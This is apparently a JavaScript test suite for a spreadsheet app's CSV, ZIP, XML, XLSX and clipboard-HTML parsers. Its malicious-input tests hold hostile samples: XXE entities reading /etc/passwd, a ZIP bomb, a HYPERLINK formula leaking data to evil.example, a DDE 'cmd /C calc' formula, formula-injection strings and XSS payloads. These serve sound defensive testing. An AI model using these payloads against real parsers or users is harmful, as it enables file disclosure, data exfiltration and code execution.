// 文件格式：CSV 解析/模糊测试、编码探测、ZIP、XML、XLSX 往返与恶意文件
import test from 'node:test';
import assert from 'node:assert/strict';
import { parseCsv, toCsv, CsvParser, detectEncoding, detectDelimiter, csvField } from '../../src/core/csv.js';
import { zip, unzip, crc32, deflateRaw } from '../../src/core/zip.js';
import { parseXml, parseAttrs, decodeXml, escapeXml } from '../../src/core/xml.js';
import { writeXlsx, readXlsx } from '../../src/core/xlsx.js';
import { makeBook } from './helper.mjs';
import { parseHtmlTable, decodeHtml } from '../../src/core/htmltable.js';
import { History } from '../../src/core/history.js';
import * as C from '../../src/core/commands.js';
import { slotVal } from '../../src/core/model.js';

function rng(seed) { let s = seed >>> 0; return () => { s = (s * 1664525 + 1013904223) >>> 0; return s / 4294967296; }; }
const hex = (h) => Uint8Array.from(h.match(/../g).map((x) => parseInt(x, 16)));
const enc = new TextEncoder();

test('CSV 基本解析：引号、转义、字段内换行、各种行结束符', () => {
  assert.deepEqual(parseCsv('a,b,c\n1,2,3\n', ','), [['a', 'b', 'c'], ['1', '2', '3']]);
  assert.deepEqual(parseCsv('a,"b,c",d\r\n"x ""q"" y","line1\nline2",\r\n', ','), [['a', 'b,c', 'd'], ['x "q" y', 'line1\nline2', '']]);
  assert.deepEqual(parseCsv('a\rb\rc', ','), [['a'], ['b'], ['c']]);
  assert.deepEqual(parseCsv('a,b\n\nc,d', ','), [['a', 'b'], [], ['c', 'd']]);
  assert.deepEqual(parseCsv('', ','), []); assert.deepEqual(parseCsv('a', ','), [['a']]); assert.deepEqual(parseCsv(',', ','), [['', '']]);
  assert.deepEqual(parseCsv('"unterminated,x\ny', ','), [['unterminated,x\ny']]);
  assert.deepEqual(parseCsv('a"b,c', ','), [['a"b', 'c']]); assert.deepEqual(parseCsv('""', ','), [['']]); assert.deepEqual(parseCsv('"a"b', ','), [['ab']]);
  assert.deepEqual(parseCsv('a\tb\n1\t2'), [['a', 'b'], ['1', '2']]); assert.deepEqual(parseCsv('a;b\n1;2'), [['a', 'b'], ['1', '2']]);
  assert.equal(detectDelimiter('a,b;c\n1,2;3\n4,5;6'), ','); assert.equal(detectDelimiter('"a,b";c\n"1,2";3'), ';');
});

test('CSV 流式解析：任意切分点结果一致（模糊 300 轮）', () => {
  const rnd = rng(99);
  const alphabet = ['a', 'b', ',', '"', '\n', '\r', ' ', '日', '""', ',,', '\r\n', '1'];
  for (let it = 0; it < 300; it++) {
    let text = '';
    const len = Math.floor(rnd() * 60);
    for (let i = 0; i < len; i++) text += alphabet[Math.floor(rnd() * alphabet.length)];
    const whole = parseCsv(text, ',');
    const p = new CsvParser(',');
    const rows = [];
    let i = 0;
    while (i < text.length) { const n = 1 + Math.floor(rnd() * 5); rows.push(...p.push(text.slice(i, i + n))); i += n; }
    rows.push(...p.end());
    assert.deepEqual(rows, whole, JSON.stringify(text));
  }
});

test('CSV 序列化往返（模糊 300 轮）与注入防护', () => {
  const rnd = rng(7);
  const cells = ['', 'a', 'a,b', 'x"y', 'line\nbreak', ' sp ', '日本語', '=1+1', '-5', '@cmd', '+1', "it's", '\ttab', 'cr\rlf', '"', ',', '😀'];
  for (let it = 0; it < 300; it++) {
    const rows = [];
    const nr = 1 + Math.floor(rnd() * 5), nc = 1 + Math.floor(rnd() * 5);
    for (let r = 0; r < nr; r++) { const row = []; for (let c = 0; c < nc; c++) row.push(cells[Math.floor(rnd() * cells.length)]); rows.push(row); }
    for (const d of [',', '\t', ';']) {
      const back = parseCsv(toCsv(rows, d), d);
      // 单列且内容为空的行在 CSV 中无法与空行区分
      const norm = (rs) => rs.map((r) => (r.length === 1 && r[0] === '' ? [] : r));
      assert.deepEqual(norm(back), norm(rows));
    }
  }
  assert.equal(csvField('=1+1', ',', true), "'=1+1"); assert.equal(csvField('+cmd|x', ',', true), "'+cmd|x"); assert.equal(csvField('-2', ',', true), "'-2");
  assert.equal(csvField('@SUM(1)', ',', true), "'@SUM(1)"); assert.equal(csvField('safe', ',', true), 'safe'); assert.equal(csvField('=1', ',', false), '=1');
  assert.equal(toCsv([[{ t: '-5' }, '-5']], ',', true), "-5,'-5\r\n");
});

test('编码探测：BOM、UTF-8、Shift_JIS、GBK', () => {
  assert.equal(detectEncoding(hex('efbbbf61')), 'utf-8'); assert.equal(detectEncoding(hex('fffe6100')), 'utf-16le'); assert.equal(detectEncoding(hex('feff0061')), 'utf-16be');
  assert.equal(detectEncoding(enc.encode('plain ascii,1,2')), 'utf-8'); assert.equal(detectEncoding(enc.encode('日本語,中文,émoji😀')), 'utf-8');
  const sjis = hex('93fa967b8cea2c94848fe30d0a82b182f182c982bf82cd2c313030'); // 日本語,売上\r\nこんにちは,100
  assert.equal(detectEncoding(sjis), 'shift_jis'); assert.equal(new TextDecoder('shift_jis').decode(sjis), '日本語,売上\r\nこんにちは,100');
  const gbk = hex('d6d0cec42ccffacadbb6ee0d0ac4e3bac32c313030'); // 中文,销售额\r\n你好,100
  assert.equal(detectEncoding(gbk), 'gbk'); assert.equal(new TextDecoder('gbk').decode(gbk), '中文,销售额\r\n你好,100');
  assert.equal(detectEncoding(hex('83658358836794bc8a70b6c5')), 'shift_jis'); // テスト半角ｶﾅ
  assert.equal(detectEncoding(new Uint8Array(0)), 'utf-8');
  assert.doesNotThrow(() => detectEncoding(hex('ff00ff80c0c1f5f6')));
});

test('CRC32 与 ZIP 往返', async () => {
  assert.equal(crc32(enc.encode('123456789')), 0xcbf43926);
  const files = [{ name: 'a.txt', data: enc.encode('hello '.repeat(1000)) }, { name: 'dir/日本.bin', data: Uint8Array.from({ length: 300 }, (_, i) => (i * 7919) & 255) }, { name: 'empty', data: new Uint8Array(0) }];
  const z = await zip(files);
  const back = unzip(z);
  assert.deepEqual([...back.keys()], ['a.txt', 'dir/日本.bin', 'empty']);
  for (const f of files) assert.deepEqual(await back.get(f.name).read(), f.data);
  assert.ok(z.length < 2000);
});

test('恶意 ZIP：炸弹、截断、条目过多、伪造偏移', async () => {
  const bomb = await zip([{ name: 'big', data: new Uint8Array(30 * 1024 * 1024) }]);
  assert.ok(bomb.length < 100000);
  const f = unzip(bomb, { maxEntries: 10, maxEntry: 1024 * 1024, maxTotal: 2 * 1024 * 1024 });
  await assert.rejects(() => f.get('big').read(), /zip.tooLarge/);
  assert.throws(() => unzip(enc.encode('not a zip at all, definitely')), /zip.invalid/);
  assert.throws(() => unzip(bomb.subarray(0, bomb.length - 10)), /zip.invalid/);
  const many = await zip(Array.from({ length: 30 }, (_, i) => ({ name: 'f' + i, data: enc.encode('x') })));
  assert.throws(() => unzip(many, { maxEntries: 10, maxEntry: 100, maxTotal: 100 }), /zip.tooMany/);
  // 把中央目录里的本地头偏移改成越界值
  const bad = (await zip([{ name: 'a', data: enc.encode('abc') }])).slice();
  const cd = bad.length - 22 - 47;
  new DataView(bad.buffer).setUint32(cd + 42, 0x7fffffff, true);
  await assert.rejects(() => unzip(bad).get('a').read(), /zip.invalid/);
  // 随机破坏字节：要么正常读出，要么抛错，绝不挂死
  const rnd = rng(5);
  const good = await zip([{ name: 'a.xml', data: enc.encode('<a>' + 'x'.repeat(500) + '</a>') }]);
  for (let i = 0; i < 60; i++) {
    const m = good.slice();
    for (let k = 0; k < 3; k++) m[Math.floor(rnd() * m.length)] = Math.floor(rnd() * 256);
    try { const fs = unzip(m); for (const e of fs.values()) await e.read(); } catch { /* 预期内的拒绝 */ }
  }
  void deflateRaw;
});

test('XML：实体、CDATA、命名空间、XXE 拒绝', () => {
  assert.equal(decodeXml('a&amp;b&lt;c&gt;&quot;&apos;&#65;&#x4e2d;&unknown;&#xD800;'), 'a&b<c>"\'A中');
  assert.equal(escapeXml('a&b<c>"\u0001'), 'a&amp;b&lt;c&gt;&quot;');
  assert.deepEqual(parseAttrs(' a="1" x:b=\'2&amp;3\' c = "4"'), { a: '1', b: '2&3', c: '4' });
  const ev = [];
  parseXml('<?xml version="1.0"?><!-- c --><x:root a="1"><b/>t&amp;1<![CDATA[<raw>]]></x:root>', { open: (n, a) => ev.push(['o', n, a.trim()]), close: (n) => ev.push(['c', n]), text: (t, cd) => ev.push(['t', t, cd]) });
  assert.deepEqual(ev, [['o', 'root', 'a="1"'], ['o', 'b', ''], ['c', 'b'], ['t', 't&amp;1', false], ['t', '<raw>', true], ['c', 'root']]);
  assert.throws(() => parseXml('<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><a>&xxe;</a>', {}), /xml.doctype/);
  assert.throws(() => parseXml('<a>' + 'x'.repeat(5000) + '<!ENTITY lol "lol"></a>', {}), /xml.doctype/);
  for (const bad of ['<a', '<a><b></a>', '<<<>>>', '<a b="', '<!-- unclosed', '<![CDATA[ unclosed', '</>', '<a/><a/>']) assert.doesNotThrow(() => parseXml(bad, { open() {}, close() {}, text() {} }));
});

async function sampleBook() {
  const b = makeBook();
  const h = new History(b.wb);
  let s2;
  h.run('a', (tx) => {
    const put = (r, c, t, sh = b.sh) => C.setInput(tx, sh, r, c, t, 'en');
    put(0, 0, 'Name'); put(0, 1, 'Qty'); put(0, 2, 'Price'); put(0, 3, 'Total'); put(0, 4, '日期');
    put(1, 0, 'Widget <b>&"x"'); put(1, 1, '3'); put(1, 2, '$1,234.50'); put(1, 3, '=B2*C2'); put(1, 4, '2024-03-05');
    put(2, 0, '  空格 と 日本語😀 '); put(2, 1, '0.1'); put(2, 2, '50%'); put(2, 3, '=B3*C3'); put(2, 4, '14:30');
    put(3, 0, 'TRUE'); put(3, 1, '=SUM(B2:B3)'); put(3, 2, '=1/0'); put(3, 3, '=IF(B4>3,"big","small")'); put(3, 4, '=XLOOKUP(3,B2:B3,A2:A3)&TEXTJOIN("-",TRUE,"a","b")');
    put(5, 0, '=SEQUENCE(2,2)'); put(8, 0, "'=not a formula"); put(9, 0, 'multi\nline');
    C.styleRanges(tx, b.sh, [{ r1: 0, c1: 0, r2: 0, c2: 4 }], { b: true, i: true, u: true, st: true, bg: '#ffee00', fc: '#112233', al: 'center', va: 'middle', wr: true, fs: 14 });
    C.borderRanges(tx, b.sh, [{ r1: 1, c1: 0, r2: 2, c2: 1 }], 'all', 'medium #ff0000');
    C.styleRanges(tx, b.sh, [{ r1: 2, c1: 1, r2: 2, c2: 1 }], { nf: '0.000' });
    C.mergeRange(tx, b.sh, { r1: 10, c1: 0, r2: 11, c2: 2 });
    C.resizeAxis(tx, b.sh, 'col', [0], 200); C.resizeAxis(tx, b.sh, 'row', [1], 40); C.hideAxis(tx, b.sh, 'row', 12, 12, true); C.hideAxis(tx, b.sh, 'col', 6, 6, true);
    C.setMeta(tx, b.sh, 'freeze', { r: 1, c: 1 }); C.setMeta(tx, b.sh, 'color', '#ff8800');
    s2 = C.addSheet(tx, "Data & 'Co' 数据");
    put(0, 0, '42', s2); put(1, 0, '=Sheet1!B2*2', s2);
    put(4, 0, "='Data & ''Co'' 数据'!A1+1");
    C.setNames(tx, [['Qty', 'Sheet1!$B$2:$B$3']]);
    put(4, 1, '=SUM(Qty)');
  });
  b.eng.recalc();
  return b;
}

test('XLSX 往返：值、公式、样式、数字格式、多表、列宽、合并、冻结、命名区域', async () => {
  const b = await sampleBook();
  const bytes = await writeXlsx(b.wb, 'en');
  const { wb, warnings } = await readXlsx(bytes, 'en');
  assert.deepEqual(warnings, []);
  assert.deepEqual(wb.sheets.map((s) => s.name), b.wb.sheets.map((s) => s.name));
  const a = b.sh, z = wb.sheets[0];
  const ext = a.extent();
  for (let r = 0; r < ext.rows; r++) for (let c = 0; c < ext.cols; c++) {
    const s1 = a.get(r, c), s2 = z.get(r, c);
    // 溢出区的值不写入文件（只保存锚点公式），所以比较槽位本身的值
    assert.deepEqual(slotVal(s2) ?? null, slotVal(s1) ?? null, `值 ${r},${c}`);
    assert.equal(s2 && s2.f, s1 && s1.f, `公式 ${r},${c}`);
    assert.deepEqual(wb.styles[z.styleAt(r, c)], b.wb.styles[a.styleAt(r, c)], `样式 ${r},${c}`);
  }
  assert.deepEqual(z.merges, a.merges); assert.deepEqual(z.freeze, a.freeze); assert.equal(z.color, '#ff8800');
  assert.equal(z.colW.get(0), 200); assert.equal(z.rowH.get(1), 40); assert.ok(z.hidR.has(12)); assert.ok(z.hidC.has(6));
  assert.equal(wb.sheets[1].get(1, 0).f, '=Sheet1!B2*2'); assert.equal(wb.names.get('qty').ref, 'Sheet1!$B$2:$B$3');
  // 第二次往返字节完全一致（输出确定性）
  const again = await writeXlsx(wb, 'en');
  assert.deepEqual(again, await writeXlsx((await readXlsx(again, 'en')).wb, 'en'));
});

test('XLSX 读取第三方风格的文件：共享公式、内联字符串、富文本、无 r 属性、内置日期格式', async () => {
  const H = '<?xml version="1.0" encoding="UTF-8"?>';
  const sheet = `${H}<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetViews><sheetView><pane ySplit="1" state="frozen"/></sheetView></sheetViews><cols><col min="2" max="3" width="20" customWidth="1"/></cols><sheetData>
<row r="1"><c r="A1" t="s"><v>0</v></c><c r="B1" t="s"><v>1</v></c><c r="C1" t="inlineStr"><is><t>inline &amp; text</t></is></c></row>
<row r="2"><c r="A2"><v>1</v></c><c r="B2"><f t="shared" ref="B2:B4" si="0">A2*2</f><v>2</v></c><c r="C2" s="1"><v>45306</v></c></row>
<row r="3"><c r="A3"><v>2</v></c><c r="B3"><f t="shared" si="0"/><v>4</v></c><c r="C3" t="b"><v>1</v></c></row>
<row><c><v>3</v></c><c><f t="shared" si="0"/><v>6</v></c><c t="e"><v>#DIV/0!</v></c><c t="str"><f>_xlfn.CONCAT("a","b")</f><v>ab</v></c></row>
</sheetData><mergeCells><mergeCell ref="E1:F2"/></mergeCells></worksheet>`;
  const files = [
    ['[Content_Types].xml', `${H}<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>`],
    ['xl/workbook.xml', `${H}<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><sheets><sheet name="Data" sheetId="5" r:id="rId7"/></sheets><definedNames><definedName name="_xlnm.Print_Area">Data!$A$1:$B$2</definedName><definedName name="Rng">Data!$A$2:$A$4</definedName></definedNames></workbook>`],
    ['xl/_rels/workbook.xml.rels', `${H}<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId7" Type="x" Target="/xl/worksheets/weird.xml"/></Relationships>`],
    ['xl/sharedStrings.xml', `${H}<sst xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><si><t>plain</t></si><si><r><rPr><b/></rPr><t>rich </t></r><r><t xml:space="preserve">text</t></r><rPh><t>ふりがな</t></rPh></si></sst>`],
    ['xl/styles.xml', `${H}<styleSheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><fonts><font><sz val="11"/></font></fonts><fills><fill><patternFill patternType="none"/></fill></fills><borders><border/></borders><cellXfs><xf numFmtId="0"/><xf numFmtId="14" applyNumberFormat="1"/></cellXfs></styleSheet>`],
    ['xl/worksheets/weird.xml', sheet],
  ].map(([name, s]) => ({ name, data: enc.encode(s) }));
  const { wb } = await readXlsx(await zip(files), 'en');
  const sh = wb.sheets[0];
  assert.equal(sh.name, 'Data'); assert.equal(sh.get(0, 0), 'plain'); assert.equal(sh.get(0, 1), 'rich text'); assert.equal(sh.get(0, 2), 'inline & text');
  assert.equal(sh.get(1, 1).f, '=A2*2'); assert.equal(sh.get(2, 1).f, '=A3*2'); assert.equal(sh.get(3, 1).f, '=A4*2'); assert.equal(sh.get(3, 1).c, 6);
  assert.equal(wb.styles[sh.styleAt(1, 2)].nf, '@date'); assert.equal(sh.get(2, 2), true); assert.equal(sh.get(3, 2), '#DIV/0!'); assert.equal(sh.get(3, 3).f, '=CONCAT("a","b")');
  assert.deepEqual(sh.freeze, { r: 1, c: 0 }); assert.equal(sh.colW.get(1), 145); assert.equal(sh.colW.get(2), 145); assert.deepEqual(sh.merges, [{ r1: 0, c1: 4, r2: 1, c2: 5 }]);
  assert.equal(wb.names.size, 1); assert.equal(wb.names.get('rng').ref, 'Data!$A$2:$A$4');
});

test('恶意 XLSX：XXE、超大共享字符串、垃圾内容、危险公式仅作为文本/惰性公式保存', async () => {
  const H = '<?xml version="1.0"?>';
  const mk = (over) => zip(Object.entries({
    'xl/workbook.xml': `${H}<workbook><sheets><sheet name="S" r:id="rId1"/></sheets></workbook>`,
    'xl/_rels/workbook.xml.rels': `${H}<Relationships><Relationship Id="rId1" Target="worksheets/sheet1.xml"/></Relationships>`,
    'xl/worksheets/sheet1.xml': `${H}<worksheet><sheetData><row r="1"><c r="A1"><v>1</v></c></row></sheetData></worksheet>`, ...over,
  }).map(([name, s]) => ({ name, data: enc.encode(s) })));
  await assert.rejects(async () => readXlsx(await mk({ 'xl/worksheets/sheet1.xml': `${H}<!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]><worksheet><sheetData><row><c t="str"><v>&e;</v></c></row></sheetData></worksheet>` })), /xml.doctype/);
  await assert.rejects(async () => readXlsx(enc.encode('PK garbage')), /zip.invalid/);
  await assert.rejects(async () => readXlsx(await zip([{ name: 'foo.txt', data: enc.encode('x') }])), /xlsx.invalid/);
  const evil = await readXlsx(await mk({ 'xl/worksheets/sheet1.xml': `${H}<worksheet><sheetData><row r="1"><c r="A1"><f>HYPERLINK("http://evil.example/?"&amp;A2,"click")</f></c><c r="B1"><f>cmd|' /C calc'!A0</f></c><c r="C1" t="str"><v>&lt;img src=x onerror=alert(1)&gt;</v></c><c r="ZZZZZ1"><v>1</v></c><c r="D99999999"><v>1</v></c></row><row r="2"><c r="A2" t="s"><v>999</v></c><c r="B2" s="77"><v>abc</v></c></row></sheetData><mergeCells><mergeCell ref="junk"/></mergeCells></worksheet>` }));
  const sh = evil.wb.sheets[0];
  assert.equal(sh.get(0, 0).f, '=HYPERLINK("http://evil.example/?"&A2,"click")'); assert.equal(sh.get(0, 2), '<img src=x onerror=alert(1)>');
  const b = makeBook();
  b.set('A1', sh.get(0, 0).f); b.set('B1', sh.get(0, 1).f);
  assert.equal(b.get('A1'), 'click'); assert.ok(String(b.get('B1')).startsWith('#'));
  // 非法 sheet 名被净化
  const named = await readXlsx(await mk({ 'xl/workbook.xml': `${H}<workbook><sheets><sheet name="a/b[c]:*?" r:id="rId1"/><sheet name="a/b[c]:*?" r:id="rId1"/></sheets></workbook>` }));
  assert.equal(named.wb.sheets.length, 2); assert.ok(!/[\\/?*[\]:]/.test(named.wb.sheets[0].name)); assert.notEqual(named.wb.sheets[0].name, named.wb.sheets[1].name);
});

test('剪贴板 HTML 表格提取：纯字符串扫描，脚本与事件属性不会被解析执行', () => {
  assert.deepEqual(parseHtmlTable('<meta charset="utf-8"><table><tbody><tr><td>1</td><td><b>Mon</b></td></tr><tr><th>a&amp;b</th><td>x<br>y</td></tr></tbody></table>'), [['1', 'Mon'], ['a&b', 'x\ny']]);
  assert.deepEqual(parseHtmlTable('<TABLE border=1><TR><TD colspan="2">wide</TD><TD>z</TD></TR><TR><TD>&nbsp;sp&#x4e2d;&#20013; </TD><TD></TD><TD>3</TD></TR></TABLE>trailing'), [['wide', '', 'z'], ['sp中中', '', '3']]);
  // Excel 风格：带 style 属性、注释、嵌套标签
  assert.deepEqual(parseHtmlTable('<html><head><style>td{color:red}</style></head><body><!--StartFragment--><table><col width=64><tr height=20><td class=xl65 style="height:15.0pt;width:48pt" align=right>1,234.50</td><td><font color="#FF0000"><span>red</span> text</font></td></tr></table><!--EndFragment--></body></html>'), [['1,234.50', 'red text']]);
  // 恶意内容：只取文本，标签与属性全部丢弃
  const evil = '<table><tr><td><img src=x onerror="alert(1)">A<script>alert(2)</script>B</td><td title="a>b" onclick=\'x()\'>C<svg onload=alert(3)></svg></td><td><a href="javascript:alert(4)">link</a></td></tr></table><img src=x onerror=alert(5)>';
  assert.deepEqual(parseHtmlTable(evil), [['AB', 'C', 'link']]);
  assert.equal(parseHtmlTable('<p>no table here</p>'), null); assert.equal(parseHtmlTable(''), null); assert.equal(parseHtmlTable(null), null);
  assert.deepEqual(parseHtmlTable('<table><tr><td>outer<table><tr><td>inner</td></tr></table>tail</td></tr></table>'), [['outerinnertail']]);
  assert.deepEqual(parseHtmlTable('<table><tr><td>unclosed'), [['unclosed']]);
  assert.equal(decodeHtml('&lt;b&gt; &unknownentity; &#0; &#xD800; &yen;5'), '<b> &unknownentity;   ¥5');
  // 模糊：任意垃圾输入不抛异常、不挂起
  let seed = 3; const rnd = () => { seed = (seed * 1664525 + 1013904223) >>> 0; return seed / 4294967296; };
  const bits = ['<table>', '</table>', '<tr>', '</tr>', '<td>', '</td>', '<td colspan=999>', '<script>', '</script>', '<br>', '&amp;', '&#x110000;', '<', '>', '"', "'", 'x', '<!--', '-->', '<td a="', '\n', '<TABLE', '&'];
  for (let i = 0; i < 3000; i++) { let s = ''; const n = Math.floor(rnd() * 25); for (let k = 0; k < n; k++) s += bits[Math.floor(rnd() * bits.length)]; assert.doesNotThrow(() => parseHtmlTable(s), s); }
  const t0 = performance.now(); parseHtmlTable('<table>' + '<tr><td a="'.repeat(20000)); parseHtmlTable('<table><tr><td>' + '<'.repeat(200000)); assert.ok(performance.now() - t0 < 3000, '病态输入耗时过长');
});
